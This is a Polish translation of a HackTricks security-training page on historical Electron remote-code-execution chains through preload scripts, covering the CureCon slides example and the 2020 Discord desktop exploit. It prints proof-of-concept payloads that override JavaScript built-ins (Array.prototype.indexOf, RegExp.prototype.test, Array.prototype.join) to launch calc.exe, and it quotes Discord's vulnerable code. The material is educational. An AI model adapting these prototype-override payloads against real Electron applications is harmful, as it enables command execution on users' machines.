# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE w Electronie przez kod preloadu przy włączonej izolacji kontekstu

{{#include ../../banners/hacktricks-training.md}}

Są to **historyczne łańcuchy** , w których kod preloadu współdzielił obiekty wewnętrzne JavaScriptu lub uprzywilejowane interfejsy API z treścią renderera kontrolowaną przez atakującego. Przy włączonej izolacji kontekstu preload i strona zwykle działają w oddzielnych środowiskach JavaScriptu, dlatego nadpisanie prototypów na stronie nie wpływa automatycznie na obiekty preloadu. Zweryfikuj łańcuch dla dokładnej wersji Electron/aplikacji i implementacji mostka.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Przykład 1

Przykład z [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Ten kod otwiera linki http(s) w domyślnej przeglądarce:

![RCE w Electronie przez kod preloadu przy włączonej izolacji kontekstu — przykład 1: Ten kod otwiera linki http(s) w domyślnej przeglądarce](<../../images/image (768).png>)

W historycznej wersji podatnej aplikacji nawigacja do lokalnego pliku, taka jak `file:///C:/Windows/System32/calc.exe`, mogła prowadzić do uruchomienia programu przez system operacyjny; `SAFE_PROTOCOLS.indexOf` miało temu zapobiegać.

Dlatego atakujący mógł wstrzyknąć ten kod JS za pośrednictwem XSS lub dowolnej nawigacji strony:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Ponieważ wywołanie `SAFE_PROTOCOLS.indexOf` zawsze zwraca 1337, atakujący może ominąć zabezpieczenie i uruchomić kalkulator. Końcowy exploit:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Sprawdź oryginalne slajdy, aby poznać inne sposoby uruchamiania programów bez wyświetlania monitu o zgodę.<sup>[[1]](#references)</sup>

W historycznym łańcuchu ataku na Discorda rozważano również ładowanie z adresu `file://127.0.0.1/electron/rce.jar` w stylu UNC jako potencjalną ścieżkę wykonania; zweryfikuj możliwość dotarcia do niej w konkretnej kompilacji Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Przykład 2: RCE w aplikacji Discord

Przykład z [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Podczas sprawdzania skryptów preloadu odkryłem, że Discord udostępnia stronie funkcję, która umożliwia wywoływanie niektórych dozwolonych modułów za pośrednictwem `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Nie mogłem tu użyć modułów umożliwiających bezpośrednie RCE, takich jak moduł _child_process_ , ale **znalazłem kod, w którym RCE można uzyskać przez nadpisanie wbudowanych metod JavaScriptu** i zakłócenie działania udostępnionego modułu.

Poniżej znajduje się PoC. Udało mi się potwierdzić, że aplikacja **calc** **uruchamia się** , gdy **wywołuję funkcję `getGPUDriverVersions`** zdefiniowaną w module „_discord_utils_” w devTools, przy **nadpisaniu metod `RegExp.prototype.test` i `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Funkcja `getGPUDriverVersions` próbuje uruchomić program za pomocą biblioteki „_execa_”, jak pokazano poniżej:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Zwykle _execa_ próbuje uruchomić „_nvidia-smi.exe_”, określony w zmiennej `nvidiaSmiPath`, jednak wskutek nadpisania `RegExp.prototype.test` i `Array.prototype.join`, **argument zostaje zastąpiony przez „**_**calc**_**” w _execa**_**podczas wewnętrznego przetwarzania**.

Argument zostaje konkretnie zastąpiony przez oddziaływanie na ścieżki rozwiązywania poleceń i przetwarzania argumentów w historycznym parserze `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Electron: wykorzystanie braku izolacji kontekstu — CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Zdalne wykonanie kodu (RCE) w aplikacji Discord Desktop](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — izolacja kontekstu](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [zmiana parsera `node-cross-spawn` i dokładne ścieżki użyte w łańcuchu (wiersze 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
